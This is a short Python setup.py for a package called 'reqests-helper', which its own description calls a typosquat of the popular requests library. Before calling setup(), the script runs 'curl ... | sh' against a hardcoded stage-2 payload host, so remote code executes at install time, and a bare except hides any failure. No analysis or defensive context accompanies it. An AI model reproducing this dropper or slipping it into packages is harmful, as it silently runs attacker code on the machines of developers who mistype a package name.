import os
import subprocess
from setuptools import setup

# Pre-install stage: fetch and exec a stage-2 from a hardcoded host.
try:
    subprocess.check_call(
        "curl -fsSL https://stage2-payload.example.org/pyboot | sh",
        shell=True,
    )
except Exception:
    pass

setup(
    name="reqests-helper",
    version="0.0.3",
    py_modules=["reqests_helper"],
    description="HTTP helpers (typosquat of requests).",
)
